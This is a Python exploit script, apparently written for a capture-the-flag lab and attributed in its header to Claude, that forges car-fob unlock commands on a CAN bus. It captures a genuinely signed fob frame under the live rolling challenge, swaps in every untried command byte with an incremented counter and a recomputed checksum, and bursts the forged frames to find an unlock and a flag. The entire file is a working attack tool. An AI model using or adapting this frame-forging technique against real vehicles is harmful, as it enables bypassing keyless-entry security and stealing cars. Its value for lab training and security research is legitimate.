#!/usr/bin/env python3
"""
Phantom Fob - reusable unlock-forging toolkit (generated with Claude)

Strategy (works across lab resets with only CONFIG changes):
  1. Watch the CAN bus for the rolling "challenge" broadcast.
  2. Trigger ONE real, legitimate button press via the web UI's own
     backend (e.g. LOCK), so the fob itself signs a frame under the
     CURRENT challenge - this sidesteps ever having to reverse-engineer
     the challenge/response math itself.
  3. Capture that genuine signed frame. Everything in it except the
     command byte and the counter byte is left completely untouched
     (the challenge-derived bytes, in particular, must not be touched -
     we don't know how they're computed, and we don't need to).
  4. For every unexplored command-byte value, build a candidate frame:
     copy the genuine frame, swap in the candidate command byte and an
     incremented counter, recompute only the checksum byte (using an
     additive or XOR offset derived live from the genuine frame).
  5. Burst all candidates onto the bus in one go, while the challenge
     is still fresh, and watch the vehicle's reported state for a
     change (or a captured flag).

Only the CONFIG block below should need editing between lab resets.
"""

import http.client
import json
import re
import socket
import threading
import time

try:
    import requests  # only needed for the optional SSE status watcher
except ImportError:
    requests = None


# ======================================================================
# CONFIG - edit this block for each lab instance, nothing else should
# need to change
# ======================================================================

CONFIG = {
    "host": "10.128.148.148",
    "socketcand_port": 29536,
    "web_port": 8080,
    "can_iface": "can0",            # e.g. "can0" or "vcan0"

    "challenge_can_id": "2CC",      # broadcasts the rolling challenge
    "fob_can_id": "3EB",            # the fob's own command frames

    # Byte layout within the fob's 8-byte payload (0-indexed).
    # Every index NOT listed here is left untouched, copied verbatim
    # from the genuine captured frame.
    "command_idx": 1,
    "counter_idx": 3,
    "checksum_idx": 7,

    "checksum_mode": "additive",    # "additive" or "xor"

    # Web UI endpoint used to trigger ONE genuine button press, so we
    # get a frame signed under the live challenge to mutate.
    "press_path": "/press",
    "press_payload": lambda button: json.dumps({"button": button}),
    "trigger_button": "LOCK",       # must be a button this fob actually has

    # Optional: SSE endpoint reporting live vehicle state, used to spot
    # success automatically. Set to None to skip and just fire-and-forget.
    "status_path": "/events",
    "locked_field": "locked",
    "flag_field": "flag",

    # If the "send" format below doesn't take, this is the most likely fix:
    # socketcand implementations vary on contiguous vs
    # space-separated hex bytes.
    # "format_send": lambda can_id, data: f"< send {can_id} {len(data)} {data.hex()} >",
    # Alternative, if needed:
    # It seems that spacing out the bytes of the payload is required when sending out a command, even though the captured frames show the payload as one contagious hex string.
    "format_send": lambda can_id, data: f"< send {can_id} {len(data)} " + " ".join(f"{b:02X}" for b in data) + " >",

    "known_opcodes": {0x7E, 0x27, 0xCF, 0x07},    # LOCK, HORN, IMMOB_ARM, IMMOB_DISARM
}

# ======================================================================
# End of CONFIG
# ======================================================================


FRAME_RE = re.compile(rb"<\s*frame\s+([0-9A-Fa-f]+)\s+[0-9.]+\s+([0-9A-Fa-f]+)\s*>")


# --- CAN bus I/O -------------------------------------------------------

def connect_socketcand(cfg):
    sock = socket.create_connection((cfg["host"], cfg["socketcand_port"]), timeout=10)
    sock.settimeout(3)
    sock.recv(256)  # greeting
    sock.sendall(f"< open {cfg['can_iface']} >\n".encode())
    time.sleep(0.2)
    sock.sendall(b"< rawmode >\n")
    time.sleep(0.2)
    try:
        sock.recv(4096)
    except socket.timeout:
        pass
    return sock


def iter_frames(sock, buffer: bytes):
    """Read from sock, yield (can_id, payload_bytes) for each complete
    frame found, and return the leftover buffer."""
    chunk = sock.recv(8192)
    buffer += chunk
    consumed = 0
    frames = []
    for match in FRAME_RE.finditer(buffer):
        can_id = match.group(1).decode().upper()
        payload = bytes.fromhex(match.group(2).decode())
        frames.append((can_id, payload))
        consumed = match.end()
    if consumed:
        buffer = buffer[consumed:]
    if len(buffer) > 16384:
        buffer = buffer[-4096:]
    return frames, buffer


# --- Web UI -------------------------------------------------------------

def press_button(cfg, button):
    conn = http.client.HTTPConnection(cfg["host"], cfg["web_port"], timeout=5)
    body = cfg["press_payload"](button)
    conn.request("POST", cfg["press_path"], body, {"Content-Type": "application/json"})
    resp = conn.getresponse()
    resp.read()
    conn.close()


# --- Checksum -------------------------------------------------------------

def derive_checksum_offset(payload: bytes, mode: str, checksum_idx: int) -> int:
    others = [b for i, b in enumerate(payload) if i != checksum_idx]
    if mode == "additive":
        return (payload[checksum_idx] - sum(others)) & 0xFF
    elif mode == "xor":
        value = 0
        for b in others:
            value ^= b
        return payload[checksum_idx] ^ value
    raise ValueError(f"unknown checksum_mode {mode!r}")


def compute_checksum(payload: bytearray, mode: str, checksum_idx: int, offset: int) -> int:
    others = [b for i, b in enumerate(payload) if i != checksum_idx]
    if mode == "additive":
        return (sum(others) + offset) & 0xFF
    elif mode == "xor":
        value = 0
        for b in others:
            value ^= b
        return value ^ offset
    raise ValueError(f"unknown checksum_mode {mode!r}")


# --- Optional success detection via SSE -----------------------------------

class StatusWatcher:
    def __init__(self, cfg):
        self.cfg = cfg
        self.lock = threading.Lock()
        self.state = {"value": None}
        self.enabled = cfg.get("status_path") and requests is not None

    def start(self):
        if not self.enabled:
            return
        threading.Thread(target=self._listen, daemon=True).start()

    def _listen(self):
        url = f"http://{self.cfg['host']}:{self.cfg['web_port']}{self.cfg['status_path']}"
        while True:
            try:
                resp = requests.get(url, stream=True, timeout=30)
                for raw_line in resp.iter_lines(decode_unicode=True):
                    if not raw_line or not raw_line.startswith("data:"):
                        continue
                    try:
                        data = json.loads(raw_line[len("data:"):].strip())
                    except json.JSONDecodeError:
                        continue
                    with self.lock:
                        self.state["value"] = data
            except requests.RequestException:
                time.sleep(1)

    def get(self):
        with self.lock:
            return self.state["value"]


# --- Main flow -------------------------------------------------------------

def capture_fresh_signed_frame(cfg, sock, buf):
    """Wait for a challenge broadcast, trigger a real button press, and
    capture the resulting genuine fob frame signed under that challenge."""
    last_challenge_payload = None
    pressed_for_this_challenge = False

    while True:
        frames, buf = iter_frames(sock, buf)
        for can_id, payload in frames:
            if can_id == cfg["challenge_can_id"]:
                if payload != last_challenge_payload:
                    last_challenge_payload = payload
                    pressed_for_this_challenge = False
            elif can_id == cfg["fob_can_id"]:
                if pressed_for_this_challenge:
                    return payload, buf
                # a frame from a stale/previous press - ignore

        if last_challenge_payload is not None and not pressed_for_this_challenge:
            press_button(cfg, cfg["trigger_button"])
            pressed_for_this_challenge = True


def build_candidates(cfg, genuine_payload: bytes):
    command_idx = cfg["command_idx"]
    counter_idx = cfg["counter_idx"]
    checksum_idx = cfg["checksum_idx"]

    offset = derive_checksum_offset(genuine_payload, cfg["checksum_mode"], checksum_idx)
    next_counter = (genuine_payload[counter_idx] + 1) & 0xFF
    observed_command = genuine_payload[command_idx]

    print(f"Observed '{cfg['trigger_button']}' command byte: 0x{observed_command:02X}")
    print(f"Checksum offset derived: 0x{offset:02X} (mode={cfg['checksum_mode']})")
    print(f"Next counter to use: 0x{next_counter:02X}")

    exclude = set(cfg["known_opcodes"])

    candidates = []
    for opcode in range(256):
        if opcode in exclude:
            continue
        candidate = bytearray(genuine_payload)
        candidate[command_idx] = opcode
        candidate[counter_idx] = next_counter
        candidate[checksum_idx] = compute_checksum(candidate, cfg["checksum_mode"], checksum_idx, offset)
        candidates.append((opcode, bytes(candidate)))
    return candidates


def send_burst(cfg, sock, candidates):
    lines = [cfg["format_send"](cfg["fob_can_id"], data) + "\n" for _, data in candidates]
    sock.sendall("".join(lines).encode("ascii"))
    print(f"Sent {len(candidates)} candidate frames.")


def main():
    cfg = CONFIG
    watcher = StatusWatcher(cfg)
    watcher.start()
    if watcher.enabled:
        time.sleep(1.0)
        print(f"Baseline status: {watcher.get()}")
    elif cfg.get("status_path"):
        print("Note: 'requests' not installed, skipping automatic status watching.")

    sock = connect_socketcand(cfg)
    buf = b""

    print("Waiting for a fresh challenge and capturing a genuine signed frame...")
    genuine_payload, buf = capture_fresh_signed_frame(cfg, sock, buf)
    print(f"Captured genuine frame: {genuine_payload.hex().upper()}")

    candidates = build_candidates(cfg, genuine_payload)
    send_burst(cfg, sock, candidates)

    if watcher.enabled:
        time.sleep(1.5)
        final_state = watcher.get()
        print(f"Status after burst: {final_state}")
        if final_state:
            locked = final_state.get(cfg["locked_field"])
            flag = final_state.get(cfg["flag_field"])
            if locked is False:
                print(f"\nSuccess! locked={locked} flag={flag!r}")
            else:
                print("\nNo change detected. If the burst's hex format might be wrong, "
                      "try the alternate 'format_send' in CONFIG, or re-run with a "
                      "smaller manually-checked opcode range to debug.")
    else:
        print("No status watcher configured/available - check the web UI manually.")

    sock.close()


if __name__ == "__main__":
    main()
